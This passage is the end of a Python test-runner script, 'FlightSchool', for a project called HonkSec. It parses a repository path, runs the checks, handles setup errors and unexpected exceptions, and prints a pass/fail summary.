    parser.add_argument("--repo", default=os.environ.get("HONKSEC_DIR", str(Path(__file__).resolve().parent.parent)),
                        help="HonkSec checkout to test (HONKSEC_DIR, default: parent of this flightschool/ folder)")
    args = parser.parse_args()
    WORK.mkdir(parents=True, exist_ok=True)
    print(f"FlightSchool test suite: repo={args.repo}", flush=True)
    try:
        run_tests(Path(args.repo).resolve())
    except SystemExit as exc:
        print(f"SETUP ERROR: {exc}", flush=True)
        return 2
    except Exception as exc:  # unexpected errors are failures, reported with context
        import traceback
        traceback.print_exc()
        check("test suite completed without unexpected exceptions", False, repr(exc))
    failed = [r for r in RESULTS if not r[1]]
    print(f"FlightSchool: {len(RESULTS) - len(failed)}/{len(RESULTS)} checks passed"
          + (f", {len(SKIPPED)} plugin test file(s) skipped" if SKIPPED else ""), flush=True)
    return 1 if failed or not RESULTS else 0


if __name__ == "__main__":
    sys.exit(main())
